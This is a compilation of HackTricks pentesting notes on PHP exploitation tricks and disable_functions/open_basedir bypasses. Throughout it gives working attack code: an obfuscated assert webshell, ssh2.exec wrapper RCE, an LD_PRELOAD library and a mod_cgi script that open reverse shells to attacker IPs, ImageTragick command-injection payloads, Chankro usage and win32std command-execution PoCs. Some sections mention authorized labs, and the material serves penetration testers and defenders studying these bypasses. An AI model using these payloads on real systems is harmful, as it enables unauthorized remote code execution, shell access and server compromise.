<?php $_=[]; $_=@"$_"; // $_='Array'; $_=$_['!'=='@']; // $_=$_[0]; $___=$_; // A $__=$_; $__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++; $___.=$__; // S $___.=$__; // S $__=$_; $__++;$__++;$__++;$__++; // E $___.=$__; $__=$_; $__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++; // R $___.=$__; $__=$_; $__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++; // T $___.=$__; $____='_'; $__=$_; $__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++; // P $____.=$__; $__=$_; $__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++; // O $____.=$__; $__=$_; $__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++; // S $____.=$__; $__=$_; $__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++; // T $____.=$__; $_=$$____; $___($_[_]); // ASSERT($_POST[_]);
```

> Source: HackTricks

---

## Using octal

```php
$_="\163\171\163\164\145\155(\143\141\164\40\56\160\141\163\163\167\144)"; #system(cat .passwd);
```

> Source: HackTricks

---

## More tricks

- **register_globals**: In **PHP < 4.1.1.1** or if misconfigured, **register_globals** may be active (or their behavior is being mimicked). This implies that in global variables like $\_GET if they have a value e.g. $\_GET\["param"]="1234", you can access it via **$param. Therefore, by sending HTTP parameters you can overwrite variables** that are used within the code. - The **PHPSESSION cookies of the same domain are stored in the same place**, therefore if within a domain **different cookies are used in different paths** you can make that a path **accesses the cookie of the path** setting the value of the other path cookie.\ This way if **both paths access a variable with the same name** you can make the **value of that variable in path1 apply to path2**. And then path2 will take as valid the variables of path1 (by giving the cookie the name that corresponds to it in path2). - When you have the **usernames** of the users of the machine. Check the address: **/\~\<USERNAME>** to see if the php directories are activated. - If a php config has **`register_argc_argv = On`** then query params separated by spaces are used to populate the array of arguments …

> Source: HackTricks

---

## Causing error after setting headers

As demonstrated in [**this thread**](https://twitter.com/pilvar222/status/1784618120902005070?t=xYn7KdyIvnNOlkVaGbgL6A&s=19), exceeding PHP input-count limits—for example, more than 1,000 GET or POST parameters or 20 uploaded files under the tested configuration—can interfere with application header-setting logic. Allowing to bypass for example CSP headers being set in codes like:

```php
<?php header("Content-Security-Policy: default-src 'none';"); if (isset($_GET["xss"])) echo $_GET["xss"];
```

> Source: HackTricks

---

## Filling a body before setting headers

If a **PHP page is printing errors and echoing back some input provided by the user**, the user can make the PHP server print back some **content long enough** so when it tries to **add the headers** into the response the server will throw and error.\ In the following scenario the **attacker made the server throw some big errors**, and as you can see in the screen when php tried to **modify the header information, it couldn't** (so for example the CSP header wasn't sent to the user): .png>)

> Source: HackTricks

---

## password_hash/password_verify

These functions are typically used to **hash passwords** and **verify** a password against a stored hash.\ PHP supports multiple algorithm constants. `PASSWORD_DEFAULT` currently uses bcrypt but is designed to change over time, while `PASSWORD_BCRYPT` produces `$2y$` hashes. Bcrypt truncates passwords at 72 bytes, so inputs sharing the same first 72 bytes verify against the same bcrypt hash.

```php
$cont=71; echo password_verify(str_repeat("a",$cont), password_hash(str_repeat("a",$cont)."b", PASSW False $cont=72; echo password_verify(str_repeat("a",$cont), password_hash(str_repeat("a",$cont)."b", PASSW True
```

> Source: HackTricks

---

## PHP Sanitization bypass & Brain Fuck

[**In this post**](https://blog.redteam-pentesting.de/2024/moodle-rce/) it's possible to find great ideas to generate a brain fuck PHP code with very few chars being allowed.\ Moreover it's also proposed an interesting way to execute functions that allowed them to bypass several checks:

```php
(1)->{system($_GET[chr(97)])}
```

> Source: HackTricks

---

## PHP Static analysis

Look if you can insert code in calls to these functions (from [here](https://www.youtube.com/watch?v=SyWUsN0yHKI&feature=youtu.be)):

```php
exec, shell_exec, system, passthru, eval, popen unserialize, include, file_put_contents $_COOKIE | if # Track attacker-controlled sources into conditional or dangerous sinks
```

When debugging an authorized PHP application, error display can be enabled in the applicable `php.ini` (for example, `/etc/php5/apache2/php.ini`) with `display_errors = On`; then restart Apache with `sudo systemctl restart apache2`. Do not enable this in production because error output may disclose secrets.

> Source: HackTricks

---

## PHP Wrappers & Protocols

PHP wrappers and protocols can sometimes **bypass application-level read or write restrictions**. For [**more information, see this page**](../../../pentesting-web/file-inclusion/index.html#lfi-rfi-using-php-wrappers-and-protocols).

> Source: HackTricks

---

## RCE abusing new $\_GET\["a"]\($\_GET\["b"])

If in a page you can **create a new object of an arbitrary class** you might be able to obtain RCE, check the following page to learn how:

> Source: HackTricks

---

## Variable variables

```php
$x = 'Da'; $$x = 'Drums'; echo $x; //Da echo $$x; //Drums echo $Da; //Drums echo "${Da}"; //Drums echo "$x ${$x}"; //Da Drums echo "$x ${Da}"; //Da Drums
```

> Source: HackTricks

---

## ssh2.exec stream wrapper RCE

When the `ssh2` extension is installed (`ssh2.so` visible under `/etc/php*/mods-available/`, `php -m`, or even an FTP-accessible `php8.1_conf/` directory), PHP registers `ssh2.*` wrappers that can be abused anywhere user input is concatenated into `fopen()/file_get_contents()` targets. An admin-only download helper such as:

```php
$wrapper = strpos($_GET['format'], '://') !== false ? $_GET['format'] : ''; $file_content = fopen($wrapper ? $wrapper . $file : $file, 'r');
```

is enough to execute shell commands over localhost SSH:

```http
GET /download.php?id=54&show=true&format=ssh2.exec://yuri:mustang@127.0.0.1:22/ping%2010.10.14.6%20-c%201#
```

* The credential portion can reuse any leaked system password (e.g., from cracked bcrypt hashes). * The trailing `#` comments out the server-side suffix (`files/<id>.zip`), so only your command runs. * Blind RCE is confirmed by watching for egress with `tcpdump -ni tun0 icmp` or by serving an HTTP canary. Swap the command for a reverse shell payload once validated:

```http
format=ssh2.exec://yuri:mustang@127.0.0.1:22/bash%20-c%20'bash%20-i%20>&%20/dev/tcp/10.10.14.6/443%200>&1'#
```

Because everything happens inside the PHP worker, the TCP …

> Source: HackTricks

---

## Filesystem Functions

Filesystem calls become dangerous when attacker-controlled data reaches a path or URL argument. For example, with `allow_url_fopen=On`, a URL can be accepted as a source path, so `copy($_GET['s'], $_GET['d'])` may fetch remote content and write it to an attacker-selected accessible destination. Similar source/sink combinations can provide file disclosure, overwrite, server-side request forgery, or a pivot to another host. **Open filesystem handler** ```php fopen tmpfile bzopen gzopen SplFileObject->__construct ``` **Write to filesystem (partially in combination with reading)** ```php chgrp chmod chown copy file_put_contents lchgrp lchown link mkdir move_uploaded_file rename rmdir symlink tempnam touch unlink imagepng // 2nd parameter is a path. imagewbmp // 2nd parameter is a path. image2wbmp // 2nd parameter is a path. imagejpeg // 2nd parameter is a path. imagexbm // 2nd parameter is a path. imagegif // 2nd parameter is a path. imagegd // 2nd parameter is a path. imagegd2 // 2nd parameter is a path. iptcembed ftp_get ftp_nb_get scandir ``` **Read from filesystem** ```php file_exists -- file_get_contents file fileatime filectime filegroup fileinode filemtime fileowner fileperms …
```

> Source: HackTricks

---

## Information Disclosure

Most of these calls are not dangerous sinks by themselves. They become information-disclosure issues when an attacker controls their use or can view sensitive returned data. Exposed `phpinfo()` output is particularly valuable because it reveals configuration, paths, extensions, and environment details.

```php
phpinfo posix_mkfifo posix_getlogin posix_ttyname getenv get_current_user proc_get_status get_cfg_var disk_free_space disk_total_space diskfreespace getcwd getlastmo getmygid getmyinode getmypid getmyuid
```

> Source: HackTricks

---

## List of functions which accept callbacks

These functions accept a string parameter which could be used to call a function of the attacker's choice. Depending on the function the attacker may or may not have the ability to pass a parameter. In that case an Information Disclosure function like phpinfo() could be used. [Callbacks / Callables](https://www.php.net/manual/en/language.types.callable.php) [Following lists from here](https://stackoverflow.com/questions/3115559/exploitable-php-functions) ```php // Function => Position of callback arguments 'ob_start' => 0, 'array_diff_uassoc' => -1, 'array_diff_ukey' => -1, 'array_filter' => 1, 'array_intersect_uassoc' => -1, 'array_intersect_ukey' => -1, 'array_map' => 0, 'array_reduce' => 1, 'array_udiff_assoc' => -1, 'array_udiff_uassoc' => array(-1, -2), 'array_udiff' => -1, 'array_uintersect_assoc' => -1, 'array_uintersect_uassoc' => array(-1, -2), 'array_uintersect' => -1, 'array_walk_recursive' => 1, 'array_walk' => 1, 'assert_options' => 1, 'uasort' => 1, 'uksort' => 1, 'usort' => 1, 'preg_replace_callback' => 1, 'spl_autoload_register' => 0, 'iterator_apply' => 1, 'call_user_func' => 0, 'call_user_func_array' => 0, 'register_shutdown_function' => 0, …
```

> Source: HackTricks

---

## Other

```php
extract // Opens the door for register_globals attacks (see study in scarlet). parse_str // works like extract if only one argument is given. putenv ini_set mail // has CRLF injection in the 3rd parameter, opens the door for spam. header // on old systems CRLF injection could be used for xss or other purposes, now it is still a problem if they do a header("location: ..."); and they do not die();. The script keeps executing after a call to header(), and will still print output normally. This is nasty if you are trying to protect an administrative area. proc_nice proc_terminate proc_close pfsockopen fsockopen apache_child_terminate posix_kill posix_mkfifo posix_setpgid posix_setsid posix_setuid
```

> Source: HackTricks

---

## PHP Code Execution

Apart from eval there are other ways to execute PHP code: include/require can be used for remote code execution in the form of Local File Include and Remote File Include vulnerabilities.

```php
${<php code>} // Legacy interpolation contexts only; ordinary reflection in a string is not enough. eval() assert() // String evaluation was removed in PHP 8.0. preg_replace('/.*/e',...) // Legacy: /e evaluated the replacement; removed in PHP 7.0. create_function() // Legacy eval-based function creation; removed in PHP 8.0. include() include_once() require() require_once() $_GET['func_name']($_GET['argument']); $func = new ReflectionFunction($_GET['func_name']); $func->invoke(); // or $func->invokeArgs(array()); // or serialize/unserialize function
```

> Source: HackTricks

---

## PHP Command Execution

**Note:** [p0wny-shell](https://github.com/flozz/p0wny-shell/blob/master/shell.php) can automatically identify available command-execution functions when others are disabled. **exec** - Returns last line of commands output ```bash echo exec("uname -a"); ``` **passthru** - Passes commands output directly to the browser ```bash echo passthru("uname -a"); ``` **system** - Passes commands output directly to the browser and returns last line ```bash echo system("uname -a"); ``` **shell_exec** - Returns commands output ```bash echo shell_exec("uname -a"); ``` \`\` (backticks) - Same as shell_exec() ```bash echo `uname -a` ``` **popen** - Opens read or write pipe to process of a command ```bash echo fread(popen("/bin/ls /", "r"), 4096); ``` **proc_open** - Similar to popen() but greater degree of control ```bash proc_close(proc_open("uname -a",array(),$something)); ``` **preg_replace** The `/e` modifier shown below is a legacy PHP 5 technique; it was removed in PHP 7.0. ```php <?php preg_replace('/.*/e', 'system("whoami");', ''); ?> ``` **pcntl_exec** - Executes a program (by default in modern and not so modern PHP you need to load the `pcntl.so` module to use this function) ```bash …
```

> Source: HackTricks

---

## disable_functions & open_basedir

**`disable_functions`** is an INI setting that prevents direct use of named internal functions. **`open_basedir`** restricts PHP filesystem operations to configured directory trees; it is an additional safeguard, not a complete operating-system sandbox.\ These settings are commonly configured in a `php.ini` or a scanned directory such as `/etc/php/7.x/*/conf.d/`. Both configurations appear in **`phpinfo()`** output: .png>)

> Source: HackTricks

---

## disable_functions Bypass

If you manage have PHP code executing inside a machine you probably want to go to the next level and **execute arbitrary system commands**. In this situation is usual to discover that most or all the PHP **functions** that allow to **execute system commands have been disabled** in **`disable_functions`.**\ The following techniques may bypass the restriction when their prerequisites are present.

> Source: HackTricks

---

## "Bypass" using PHP capabilities

Note that using **PHP** you can **read and write files, create directories and change permissions**.\ You can even **dump databases**.\ Maybe using **PHP** to **enumerate** the box you can find a way to escalate privileges/execute commands (for example reading some private ssh key). The [phpwebshelllimited](https://github.com/carlospolop/phpwebshelllimited) project makes these filesystem and enumeration actions easier; many other web shells expose similar operations.

> Source: HackTricks

---

## Bypassing using other system functions

Just return to the beginning of this page and **check if any of the command executing functions isn't disabled and available in the environment**. If you find just 1 of them, you will be able to use it to execute arbitrary system commands.

> Source: HackTricks

---

## LD_PRELOAD bypass

Some PHP functions, such as certain `mail()` configurations, invoke external binaries. If PHP can set `LD_PRELOAD` and launch a dynamically linked child process without the variable being stripped, an attacker may force that process to load a malicious library.

> Source: HackTricks

---

## Bypass using Chankro

To automate this chain, you can use [**Chankro**](https://github.com/TarlogicSecurity/Chankro), which generates a PHP exploit to upload and invoke through the vulnerable application.\ **Chankro** writes the library and payload to the victim's disk, then uses the **`LD_PRELOAD` technique and PHP `mail()`** to execute the payload. Note that in order to use **Chankro**, `mail` and `putenv` **cannot appear inside the `disable_functions` list**.\ The following example creates a 64-bit Chankro exploit that runs `whoami` and saves its output in `/tmp/chankro_shell.out`. Chankro writes the library and payload under `/tmp`, and produces `bicho.php` for upload to the target:

```php
#!/bin/sh whoami > /tmp/chankro_shell.out
```

```bash
python2 chankro.py --arch 64 --input shell.sh --path /tmp --output bicho.php
```

If you find that **mail** function is blocked by disabled functions, you may still be able to use the function **mb_send_mail.**\ More information about this technique and Chankro here: [https://www.tarlogic.com/en/blog/how-to-bypass-disable_functions-and-open_basedir/](https://www.tarlogic.com/en/blog/how-to-bypass-disable_functions-and-open_basedir/)

> Source: HackTricks

---

## Functions that can be used to bypass disable_functions with LD_PRELOAD

- **`mail`** - **`mb_send_mail`**: Effective when the `php-mbstring` module is installed. - **`imap_mail`**: Works if `php-imap` module is present. - **`libvirt_connect`**: Requires the `php-libvirt-php` module. - **`gnupg_init`**: Utilizable with the `php-gnupg` module installed. - **`new imagick()`**: This class can be abused to bypass restrictions. Detailed exploitation techniques can be found in a comprehensive [**writeup here**](https://blog.bi0s.in/2019/10/23/Web/BSidesDelhi19-evalme/). You can [**find here**](https://github.com/tarunkant/fuzzphunc/blob/master/lazyFuzzer.py) the fuzzing script that was used to find those functions. Here is a library you can compile to abuse the `LD_PRELOAD` env variable:

```php
#include <unistd.h> #include <sys/types.h> #include <stdio.h> #include <stdlib.h> uid_t getuid(void){ unsetenv("LD_PRELOAD"); system("bash -c \"sh -i >& /dev/tcp/127.0.0.1/1234 0>&1\""); return 1; }
```

> Source: HackTricks

---

## open_basedir Bypass

`open_basedir` restricts path-based PHP filesystem operations outside its configured trees, including many reads, writes, and directory listings. It does not constrain every extension or external process in the same way. If you can execute arbitrary PHP, test the following techniques against the target version and configuration.

> Source: HackTricks

---

## Full open_basedir bypass abusing FastCGI

If you want to **learn more about PHP-FPM and FastCGI** you can read the [first section of this page](disable_functions-bypass-php-fpm-fastcgi.md).\ If **`php-fpm`** is configured you can abuse it to completely bypass **open_basedir**: .png>) .png>) First find the **PHP-FPM Unix socket**. It is commonly under `/var/run` or `/run`, so the preceding directory-listing code may locate it.\ Code from [here](https://balsn.tw/ctf_writeup/20190323-0ctf_tctf2019quals/#wallbreaker-easy). ```php <?php /** * Note : Code is released under the GNU LGPL * * Please do not change the header of this file * * This library is free software; you can redistribute it and/or modify it under the terms of the GNU * Lesser General Public License as published by the Free Software Foundation; either version 2 of * the License, or (at your option) any later version. * * This library is distributed in the hope that it will be useful, but WITHOUT ANY WARRANTY; * without even the implied warranty of MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. * * See the GNU Lesser General Public License for more details. */ /** * Handles communication with a FastCGI application * * @author Pierrick Charron …
```

> Source: HackTricks

---

## Listing dirs with glob:// bypass

In this first example the `glob://` protocol with some path bypass is used:

```php
<?php $file_list = array(); $it = new DirectoryIterator("glob:///v??/run/*"); foreach($it as $f) { $file_list[] = $f->__toString(); } $it = new DirectoryIterator("glob:///v??/run/.*"); foreach($it as $f) { $file_list[] = $f->__toString(); } sort($file_list); foreach($file_list as $f){ echo "{$f}"; }
```

**Note1**: In the path you can also use `/e??/*` to list `/etc/*` and any other folder.\ **Note2**: It looks like part of the code is duplicated, but that's actually necessary!\ **Note3**: This example is only useful to list folders not to read files

> Source: HackTricks

---

## Disable Functions Bypass - dl Function

`dl()` lets PHP load a shared extension at runtime. If you can make it load an attacker-controlled module, you can register a new PHP function that internally calls `execve`, `system`, or any other native primitive and therefore bypass `disable_functions`. This is a **real** primitive, but on modern targets it is far less common than older writeups suggest.

> Source: HackTricks

---

## Attacker notes

- Do not assume this works remotely just because `function_exists("dl")` returns true in some documentation or old writeup; validate the live SAPI - A failed `dl()` attempt may kill the PHP worker if the module is incompatible - From PHP 8 onward, disabled functions are removed from the function table, so userland enumeration may differ from older posts - If you cannot write to `extension_dir`, this technique is usually less practical than FPM/FastCGI, `LD_PRELOAD`, or module-specific bypasses already covered in this section

> Source: HackTricks

---

## Fast triage from a foothold

Before building anything, collect the exact parameters that the module must match:

```php
<?php phpinfo(); echo "PHP_VERSION=" . PHP_VERSION . PHP_EOL; echo "PHP_SAPI=" . php_sapi_name() . PHP_EOL; echo "ZTS=" . (PHP_ZTS ? "yes" : "no") . PHP_EOL; echo "INT_BITS=" . (PHP_INT_SIZE * 8) . PHP_EOL; echo "enable_dl=" . ini_get("enable_dl") . PHP_EOL; echo "extension_dir=" . ini_get("extension_dir") . PHP_EOL; echo "disabled=" . ini_get("disable_functions") . PHP_EOL; ?>
```

What you care about: - `PHP_SAPI`: if this is `fpm-fcgi` or `apache2handler`, `dl()` is usually a dead end for web exploitation - `extension_dir`: the payload must be loaded from here - `PHP Version`, architecture, debug/non-debug, and ZTS/non-ZTS: your module must match them - `disable_functions`: confirm whether `dl` is absent because it is disabled or because the SAPI does not support it

> Source: HackTricks

---

## Loading and using the extension

If the target really supports `dl()` and the module is inside `extension_dir`, the runtime side is simple:

```php
<?php if (!extension_loaded('bypass')) { dl('bypass.so'); // use the correct filename for the target platform } echo bypass_exec($_GET['cmd']); ?>
```

On Windows the filename will typically be a `.dll`, while on Unix-like targets it will usually be a `.so`.

> Source: HackTricks

---

## On the attacker box

```bash
mkdir bypass && cd bypass phpize ./configure make
```

The resulting shared object will usually be under `modules/`. If you are building on a different environment than the target, treat the produced file as a draft until you verify that the ABI matches the victim.

> Source: HackTricks

---

## You normally need write access to `extension_dir`

This is the biggest bottleneck. `dl()` takes the **extension filename**, and PHP loads it from `extension_dir`. In practice, this means that a normal arbitrary file upload to `/var/www/html/uploads` is not enough. You still need a path to place a `.so`/`.dll` where PHP will actually load extensions from. Realistic situations where this becomes exploitable: - CTFs or intentionally weak labs where `extension_dir` is writable - Shared-hosting or container mistakes that expose a writable extension path - A separate arbitrary file write primitive that already reaches `extension_dir` - Post-exploitation scenarios where you already escalated enough to drop files there

> Source: HackTricks

---

## The module must match the target build

Matching only `PHP_VERSION` is not enough. The extension also needs to match: - OS and CPU architecture - libc/toolchain expectations - `ZEND_MODULE_API_NO` - debug vs non-debug build - ZTS vs NTS If those do not match, `dl()` will fail or crash the process.

> Source: HackTricks

---

## `open_basedir` is not the main defense here

Once you can place the module in `extension_dir` and call `dl()`, the extension code executes inside the PHP process. At that point the relevant barrier was not `open_basedir`, but the ability to land a valid shared object in the extension loading path.

> Source: HackTricks

---

## Why this bypass is uncommon today

The main blockers are: - `dl()` must exist and must not be disabled - `enable_dl` must still allow dynamic loading - The target SAPI must support `dl()` - The payload must be a valid PHP extension compiled for the **same target ABI** - The extension must be reachable from the configured `extension_dir` The official PHP manual is the most important reality check here: **`dl()` is only available for CLI and embed SAPIs, and for the CGI SAPI when run from the command line**. That means the technique is **usually not available in normal PHP-FPM/mod_php web requests**, so check the SAPI before spending time building a payload. Also note that `enable_dl` is an `INI_SYSTEM` setting and, as of **PHP 8.3.0**, PHP documents it as **deprecated**, so you usually cannot flip it at runtime from attacker-controlled PHP code. If `dl()` is not viable, go back to the broader list of [module/version dependent bypasses](README.md).

> Source: HackTricks

---

## Historical ImageTragick `disable_functions` Bypass via Imagick

> The historical *ImageTragick* command injection (CVE-2016-3714) can be reached when the PHP **Imagick** extension passes crafted content to a vulnerable ImageMagick backend and an unsafe delegate/coder policy permits the required operation. The injected command runs outside PHP's function-dispatch mechanism, so PHP's `disable_functions` directive does not stop it. > > The original PoC published by RicterZ (Chaitin Security Research Lab) in May 2016 is reproduced below. It is useful when auditing legacy installations, but neither a current PHP version nor an Imagick extension version alone proves exposure: the ImageMagick backend version, delegate configuration, and active `policy.xml` determine reachability. The original Safebuff post is no longer reliably available; the preserved exploit is also mirrored by VFocus. ```php # Exploit Title : PHP Imagick disable_functions bypass # Exploit Author: RicterZ (ricter@chaitin.com) # Versions : Imagick <= 3.3.0 | PHP >= 5.4 # Tested on : Ubuntu 12.04 (ImageMagick 6.7.7) # Usage : curl "http://target/exploit.php?cmd=id" <?php // Print the local hardening status printf("Disable functions: %s\n", ini_get("disable_functions")); $cmd = …
```

> Source: HackTricks

---

## Modern payload variants

```php
// --- Variant using the video coder discovered in 2023 --- $exp = <<<MAGICK push graphic-context image over 0,0 0,0 'vid:dummy.mov" -define video:pixel-format="rgba`uname -a > /tmp/pwned`" " dummy' pop graphic-context MAGICK; $img = new Imagick(); $img->readImageBlob($exp);
```

If command execution is confirmed in an authorized lab, useful impact checks include: * **File write** – `... > /var/www/html/shell.php` (write web-shell outside *open_basedir*) * **Reverse shell** – `bash -c "bash -i >& /dev/tcp/attacker/4444 0>&1"` * **Enumerate** – `id; uname -a; cat /etc/passwd`

> Source: HackTricks

---

## Quick detection & enumeration

```bash
# PHP side php -r 'echo phpversion(), "\n"; echo Imagick::getVersion()["versionString"], "\n";' # System side convert -version | head -1 # ImageMagick version convert -list policy | grep -iE 'mvg|https|video|text' # dangerous coders still enabled?
```

An enabled `MVG`, `URL`, `VIDEO`, or delegate entry is attack surface, not proof of exploitation. Confirm the backend package's security status, identify the active policy path in the output, and use a harmless marker command in an isolated test environment.

> Source: HackTricks

---

## Version and policy scope

* CVE-2016-3714 affects ImageMagick before 6.9.3-10 and the early 7.x releases before 7.0.1-1. Distribution backports mean package versions must be checked against the vendor advisory, not only compared lexically. * Other delegate command-injection bugs have had different inputs and affected ranges. Do not assume the original MVG payload demonstrates them: * **CVE-2020-29599** – command injection through an unsanitized PDF `-authenticate` value, fixed in 6.9.11-40 and 7.0.10-40. * **GitHub issue #6338** (2023) – injection in the *video:* delegate. Issue #6338 reported the `video:vsync`/`video:pixel-format` behavior against ImageMagick 7.1.0-1. The issue record does not state a universal fixed version, so verify the distribution's patch status and reproduce the exact input in an isolated lab before reporting it. An earlier version also listed `ps:` and `text:` as coder-family leads. Those identifiers are retained for policy review and targeted testing, but they should not be presented as alternate names for CVE-2020-29599: that CVE concerns an unsanitized PDF `-authenticate` value.

> Source: HackTricks

---

## mod_cgi

When Apache enables `mod_cgi` alongside PHP, an attacker who can write both `.htaccess` and a file in a web-accessible directory may register a new CGI extension and execute that file outside the PHP interpreter. The following proof of concept checks those prerequisites, writes the handler configuration, and invokes a shell script. ```php <?php // Requires mod_cgi, a writable directory, and .htaccess overrides. $cmd = "nc -c '/bin/bash' 172.16.15.1 4444"; // Command to execute. $shellfile = "#!/bin/bash\n"; $shellfile .= "echo -ne \"Content-Type: text/html\\n\\n\"\n"; // CGI response header. $shellfile .= "$cmd"; function checkEnabled($text, $condition, $yes, $no) { echo "$text: " . ($condition ? $yes : $no) . "\n"; } if (!isset($_GET['checked'])) { @file_put_contents('.htaccess', "\nSetEnv HTACCESS on", FILE_APPEND); // Test whether .htaccess is honored. header('Location: ' . $_SERVER['PHP_SELF'] . '?checked=true'); // Run the check again. } else { $modcgi = in_array('mod_cgi', apache_get_modules()); $writable = is_writable('.'); $htaccess = !empty($_SERVER['HTACCESS']); checkEnabled("Mod-Cgi enabled",$modcgi,"Yes","No"); checkEnabled("Is writable",$writable,"Yes","No"); …
```

> Source: HackTricks

---

## PHP `pcntl_exec` Command Execution

If the PCNTL extension is loaded and `pcntl_exec` is not itself disabled, the function can start an executable even when more familiar command-execution functions are listed in `disable_functions`. `pcntl_exec` replaces the current process; it does not create a child process, and its arguments must be supplied as an array. The following minimal example executes `ls -l /var/tmp`. It is adapted from an older `disable_functions` bypass demonstration. ```php <?php $program = '/bin/ls'; $arguments = ['-l', '/var/tmp']; if (function_exists('pcntl_exec')) { pcntl_exec($program, $arguments); } // This line is reached only if pcntl_exec() fails. echo "pcntl_exec failed\n"; ?> ``` This technique is Unix-specific and can terminate or replace a PHP worker process. Use it only in an authorized test environment. For a request-driven lab check, keep the argument as an array; passing a string as the second parameter is invalid. Because `pcntl_exec()` replaces the PHP process, command output is written directly to the current response or process streams rather than returning to PHP: ```php <?php if (function_exists('pcntl_exec') && isset($_REQUEST['cmd'])) { pcntl_exec('/bin/bash', ['-c', …
```

> Source: HackTricks

---

## PHP 5.2 `fopen` `safe_mode` Bypass

This historical local exploit targets a `safe_mode` restriction-bypass issue reported in PHP 5.2.0. In a shared-hosting scenario where an attacker could already execute PHP code, a crafted `srpath://` URI passed to `fopen` could write a file outside the intended location. This is not a general bypass for modern PHP because `safe_mode` and its related configuration options were removed in PHP 5.4.

```bash
php -r 'fopen("srpath://../../../../../../../dir/pliczek", "a");'
```

> Source: HackTricks

---

## PHP 5.2.3 - Win32std ext Protections Bypass

This is a **legacy Windows-only bypass** that depends on the old **`win32std`** PECL extension exposing **`win_shell_execute()`**. It is useful in **CTFs, old appliances, and abandoned shared-hosting stacks**, but it is **not** a generic modern `disable_functions` bypass.

> Source: HackTricks

---

## reality check

The easiest false positive here is **seeing `win32std` and assuming RCE**. Before spending time on payloads, verify the exact exported functions:

```php
<?php var_dump(extension_loaded('win32std')); print_r(get_extension_funcs('win32std')); var_dump(function_exists('win_shell_execute')); ?>
```

Things worth checking from a shell or via `phpinfo()`: - **Package age**: the original PECL `win32std` package was released as **1.0 beta in 2003** and is currently marked **unmaintained**. - **Fork drift**: you may find PHP 7/8 community ports of `win32std`, but some README files only advertise helpers such as `win_beep`, `win_play_wav`, and `win_create_link`. If `win_shell_execute` is missing from `get_extension_funcs('win32std')`, this page does **not** apply. - **SAPI/account context**: the process will run as the web-server identity (`IUSR`, `apache`, `LocalSystem`, service account, etc.), so post-exploitation impact depends on that token. If `win32std` is absent, look at the parent page for **different** `disable_functions` / `open_basedir` bypasses, or at [the other legacy Windows trick in this section](disable_functions-bypass-php-less-than-5.2.9-on-windows.md).

> Source: HackTricks

---

## Constraints

- **Legacy only**: `safe_mode` disappeared in later PHP branches, so this page is mainly useful for historical targets and labs. - **Extension dependent**: without `win32std`, there is no bypass here. - **Windows only**: this has no value on Linux/*nix targets. - **Not a modern sandbox escape**: if you only control a recent PHP 8 Windows target, do not expect this primitive unless someone intentionally installed an old or custom `win32std` build that still exports `win_shell_execute()`.

> Source: HackTricks

---

## Operator notes

- The line `system("cmd.exe");` in the PoC is only a **sanity check** to show that the normal built-in execution function is blocked. The actual bypass is the subsequent **`win_shell_execute()`** call. - The relative path to `cmd.exe` is a convenience trick for old deployments. If you already know an absolute path, prefer passing it directly. - This is primarily a **process execution** primitive. If you need a broader survey of newer `disable_functions` / `open_basedir` bypasses, go back to the parent page: - On **modern** Windows PHP targets, the interesting pivot is usually **not** `win32std` but another bug or exposed feature set. For example, vulnerable PHP-CGI deployments on Windows were hit in 2024 by **CVE-2024-4577** argument injection, which is a completely different path from this extension-based trick.

> Source: HackTricks

---

## Original PoC

The original SafeBuff post is no longer available; Exploit-DB preserves a mirror of shinnai's PoC.

```php
<?php //PHP 5.2.3 win32std extension safe_mode and disable_functions protections bypass //author: shinnai //mail: shinnai[at]autistici[dot]org //site: http://shinnai.altervista.org //Tested on xp Pro sp2 full patched, worked both from the cli and on apache //Thanks to rgod for all his precious advises :) //I set php.ini in this way: //safe_mode = On //disable_functions = system //if you launch the exploit from the CLI, cmd.exe will be executed //if you browse it through apache, you'll see a new cmd.exe process activated in taskmanager if (!extension_loaded("win32std")) die("win32std extension required!"); system("cmd.exe"); //just to be sure that protections work well win_shell_execute("..\\..\\..\\..\\windows\\system32\\cmd.exe"); ?>
```

> Source: HackTricks

---

## Practical operator payload

The original PoC only proves that **process creation** is possible. In a web context you usually want **command output**, and `win_shell_execute()` returns a boolean, not the spawned process output. Redirect stdout/stderr to a readable file and then fetch it through PHP:

```php
<?php $tmp = 'C:\\Windows\\Temp\\ht-win32std.txt'; @unlink($tmp); win_shell_execute( 'C:\\Windows\\System32\\cmd.exe', '', '/c (whoami && hostname) > "' . $tmp . '" 2>&1', 'C:\\Windows\\Temp' ); sleep(1); echo nl2br(htmlentities(@file_get_contents($tmp))); ?>
```

A more realistic variant drops a one-shot batch file or PowerShell command into a writable directory and uses redirection for exfiltration. Because the child process is running under Windows, its file access is constrained by **OS permissions**, not by PHP `open_basedir`.

> Source: HackTricks

---

## Preconditions

- **Windows target** - **Very old PHP branch** where `safe_mode` still existed - **`win32std` PECL extension loaded** - The hosting context must allow the spawned process to start under the web server account Practical notes: - The original PoC was tested on **PHP 5.2.3 / Windows XP SP2**. - This technique is mostly relevant when you see `phpinfo()` output or an extension list containing **`win32std`**. - Do **not** assume modern community forks behave the same way. The historical PECL package is unmaintained and some newer forks keep helper/resource APIs but no longer expose `win_shell_execute()`, so the primitive is tied to the older extension line unless you confirm the function still exists.

> Source: HackTricks

---

## Why it works

`disable_functions` only blocks the PHP internals explicitly listed in `php.ini`. If a third-party extension exposes a helper that eventually reaches the OS itself, that helper is **outside** the disabled built-in function set unless the admin also removes the extension or blocks that exact entry point. In this case, the primitive is:

```php
win_shell_execute("..\\..\\..\\..\\windows\\system32\\cmd.exe");
```

The old `win32std` extension documented `win_shell_execute(string absolute_path[, string action, string args, string dir])` as a wrapper around normal Windows shell actions. In practice, on vulnerable legacy installs this gives you a process-spawning primitive even if common functions such as `system()` were disabled.

> Source: HackTricks

---

## PHP 5.2.4 and 5.2.5 PHP cURL

